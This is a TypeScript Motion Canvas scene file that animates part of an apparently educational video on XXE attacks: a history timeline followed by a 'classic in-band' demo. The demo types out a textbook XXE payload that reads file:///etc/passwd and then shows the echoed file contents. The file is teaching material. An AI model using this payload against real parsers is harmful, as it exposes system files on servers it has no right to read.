// Scene 02 — PART 2a. Where the hole came from (timeline 1998 -> 2002 ->
// today, camera pushes on the 2002 advisory) and the classic in-band payload
// (define entity -> reference it -> file comes back in the response).
import { Line, Node, Rect, Txt, makeScene2D } from "@motion-canvas/2d";
import {
  all,
  createRef,
  createSignal,
  easeInCubic,
  easeInOutCubic,
  easeOutBack,
  easeOutCubic,
  waitFor,
  type ThreadGenerator,
} from "@motion-canvas/core";
import {
  Backdrop,
  CaptionRail,
  Chip,
  CodeEditor,
  C,
  FA,
  MONO,
  ShotRunner,
  cameraTravel,
} from "../components";

const D: Record<string, number> = { "5": 34.13333333333333, "6": 18.033333333333335 };

const CAPS: Record<string, string> = {
  "5": "External entities weren't a mistake, they were a feature — a way to assemble documents out of shared pieces, written into the XML spec in 1998. Nobody thought hard about what happens when the document comes from someone you don't trust. In 2002, researcher Gregory Steuck published the first public write-up naming the attack XXE and showing that popular SOAP and XML-RPC parsers would fetch files or open connections on request.",
  "6": "This is the direct version. Define the entity, reference it inside a normal-looking field, and if the app echoes that field back, the file comes with it. This is called in-band, or classic, XXE — you see the data in the response.",
};

export default makeScene2D(function* (view) {
  const clock = createSignal(0);
  const cap = new CaptionRail();
  const stage = createRef<Node>();

  view.add(
    <>
      <Backdrop tag="XXE · ORIGIN & CLASSIC" index="02" />
      <Node ref={stage} />
      {cap}
    </>,
  );

  const shots = new ShotRunner(cap, clock, D, CAPS);
  const shot = (id: string, body: ThreadGenerator, world?: Node) => shots.run(id, body, world);

  // ---------------- shot 5: timeline 1998 -> 2002 -> today ------------------
  const w5 = createRef<Node>();
  const tl = createRef<Node>();
  const bar = createRef<Line>();
  const m98 = createRef<Node>();
  const m02 = createRef<Node>();
  const mNow = createRef<Node>();
  const lateChip = createRef<Node>();

  stage().add(
    <Node ref={w5} opacity={0}>
      <Txt text="WHERE THE HOLE CAME FROM" fill={C.muted} fontFamily={MONO} fontSize={22} letterSpacing={6} x={0} y={-382} />
      <Node ref={tl}>
        <Line ref={bar} points={[[-760, 30], [760, 30]]} stroke={C.mint} lineWidth={4} />
        <Rect x={-760} y={30} width={14} height={14} fill={C.mint} />
        <Rect x={760} y={30} width={14} height={14} fill={C.mint} />
        <Node ref={m98} x={-600} opacity={0}>
          <Rect y={30} width={18} height={18} fill={C.amber} />
          <Txt text="1998" fill={C.amber} fontFamily={MONO} fontSize={46} fontWeight={800} y={-44} />
          <Txt text="XML 1.0 spec published — external entities are a feature" fill={C.silver} fontFamily={MONO} fontSize={18} y={104} width={320} textAlign="center" />
        </Node>
        <Node ref={m02} x={-20} opacity={0}>
          <Rect y={30} width={18} height={18} fill={C.amber} />
          <Txt text="2002" fill={C.amber} fontFamily={MONO} fontSize={46} fontWeight={800} y={-44} />
          <Txt text="Gregory Steuck publishes the first public XXE advisory on Bugtraq" fill={C.silver} fontFamily={MONO} fontSize={18} y={104} width={330} textAlign="center" />
        </Node>
        <Node ref={mNow} x={620} opacity={0}>
          <Rect y={30} width={18} height={18} fill={C.coral} />
          <Txt text="TODAY" fill={C.coral} fontFamily={MONO} fontSize={40} fontWeight={800} y={-44} />
          <Txt text="still in the OWASP Top 10 — still default-on in plenty of parsers" fill={C.silver} fontFamily={MONO} fontSize={18} y={104} width={330} textAlign="center" />
        </Node>
      </Node>
      <Node ref={lateChip} y={300} opacity={0}>
        <Chip text={`${FA.hourglass}  twenty-plus years old, still shipping`} color={C.coral} size={20} />
      </Node>
    </Node>,
  );
  bar().end(0);

  yield* shot("5", (function* (): ThreadGenerator {
    const budget = D["5"] - 1.0;
    const T = () => clock() - 0.3;
    yield* w5().opacity(1, 0.45, easeOutCubic);
    yield* all(bar().end(1, 2.2, easeInOutCubic), cameraTravel(stage(), "track-right", 2.2));
    yield* all(m98().opacity(1, 0.3, easeOutCubic), m98().position.y(0, 0.3, easeOutBack));
    const until2002 = budget * 0.36;
    if (T() < until2002) yield* waitFor(until2002 - T());
    yield* all(m02().opacity(1, 0.3, easeOutCubic), m02().position.y(0, 0.3, easeOutBack));
    // hard zoom-in on the 2002 advisory — fade the 1998 annotation out of the way
    yield* all(
      tl().scale(1.55, 1.0, easeInOutCubic),
      tl().position([52, 46], 1.0, easeInOutCubic),
      m98().opacity(0, 0.5, easeInCubic),
    );
    yield* waitFor(Math.max(0.3, budget * 0.74 - T()));
    // pull back out to the whole timeline
    yield* all(
      tl().scale(1, 1.1, easeInOutCubic),
      tl().position([0, 0], 1.1, easeInOutCubic),
      m98().opacity(1, 0.6, easeOutCubic),
    );
    yield* all(mNow().opacity(1, 0.3, easeOutCubic), mNow().position.y(0, 0.3, easeOutBack));
    yield* lateChip().opacity(1, 0.35, easeOutCubic);
    yield* cameraTravel(stage(), "pull", 0.8);
    const idle = budget - T();
    if (idle > 0) yield* waitFor(idle);
  })(), w5());

  // ---------------- shot 6: classic in-band XXE ----------------------------
  const w6 = createRef<Node>();
  const payload = createRef<CodeEditor>();
  const respLines: Txt[] = [];
  const respBody = createRef<Node>();
  const leakHi = createRef<Rect>();
  const wire = createRef<Line>();
  const inband = createRef<Node>();

  stage().add(
    <Node ref={w6} opacity={0}>
      <CodeEditor ref={payload} x={-455} y={-30} w={780} h={440} title="evil.xml" fs={23} dots={false} accent={C.coral} />
      <Node x={470} y={-30}>
        <Rect width={800} height={440} fill={C.panel} stroke={C.rule} lineWidth={2.5} clip>
          <Rect width={800} height={44} y={-198} fill={C.raised}>
            <Txt text={`${FA.paperPlane}  RESPONSE  ·  200 OK`} fill={C.mintSoft} fontFamily={MONO} fontSize={20} fontWeight={700} x={-382} offsetX={-1} />
          </Rect>
          <Rect width={800} height={2} y={-176} fill={C.rule} />
          <Rect ref={leakHi} x={10} y={-30} width={700} height={190} fill={C.coral} opacity={0} />
          <Node ref={respBody} x={-368} y={-140} />
        </Rect>
      </Node>
      <Line ref={wire} points={[[-560, 120], [-250, 210], [66, -120]]} stroke={C.amber} lineWidth={3} lineDash={[10, 8]} endArrow arrowSize={16} />
      <Node ref={inband} x={470} y={250} opacity={0}>
        <Chip text={`${FA.eye}  in-band: the leak is right there in the response`} color={C.mint} size={20} />
      </Node>
    </Node>,
  );
  wire().end(0);

  const respRows = [
    "<data>",
    "  <id>root:x:0:0:root:/root:/bin/bash",
    "      daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin",
    "      bin:x:2:2:bin:/bin:/usr/sbin/nologin",
    "      sys:x:3:3:sys:/dev:/usr/sbin/nologin",
    "  </id>",
    "</data>",
  ];
  for (let i = 0; i < respRows.length; i++) {
    const t = new Txt({
      text: respRows[i],
      fill: i === 0 || i >= 5 ? C.xml : C.file,
      fontFamily: MONO,
      fontSize: 21,
      x: 0,
      y: i * 34,
      offsetX: -1,
      opacity: 0,
    });
    respBody().add(t);
    respLines.push(t);
  }

  yield* shot("6", (function* (): ThreadGenerator {
    const budget = D["6"] - 1.0;
    const T = () => clock() - 0.3;
    yield* w6().opacity(1, 0.45, easeOutCubic);
    payload().setLines(
      [
        [{ t: '<?xml version="1.0"?>', c: C.dim }],
        [{ t: "<!DOCTYPE ", c: C.xml }, { t: "foo", c: C.amber }, { t: " [", c: C.xml }],
        [{ t: "<!ENTITY ", c: C.xml }, { t: "xxe", c: C.amber }, { t: " ", c: C.xml }, { t: "SYSTEM", c: C.coral }, { t: ' "', c: C.xml }, { t: "file:///etc/passwd", c: C.mintSoft }, { t: '">', c: C.xml }],
        [{ t: "]>", c: C.xml }],
        [{ t: "<data><", c: C.xml }, { t: "id", c: C.amber }, { t: ">", c: C.xml }, { t: "&xxe;", c: C.amber }, { t: "</", c: C.xml }, { t: "id", c: C.amber }, { t: "></", c: C.xml }, { t: "data", c: C.amber }, { t: ">", c: C.xml }],
      ],
      60,
    );
    yield* payload().typeAll(52, 0.18);
    // the app echoes the field back: response streams in
    const untilResp = budget * 0.46;
    if (T() < untilResp) yield* waitFor(untilResp - T());
    yield* cameraTravel(stage(), "track-right", 0.8);
    for (const t of respLines) {
      yield* t.opacity(1, 0.12);
      yield* waitFor(0.06);
    }
    yield* leakHi().opacity(0.16, 0.3, easeOutCubic);
    // line from &xxe; across to the echoed <id>
    yield* wire().end(1, 0.7, easeInOutCubic);
    yield* all(inband().opacity(1, 0.4, easeOutCubic), cameraTravel(stage(), "push", 0.9));
    const idle = budget - T();
    if (idle > 0) yield* waitFor(idle);
  })(), w6());
});
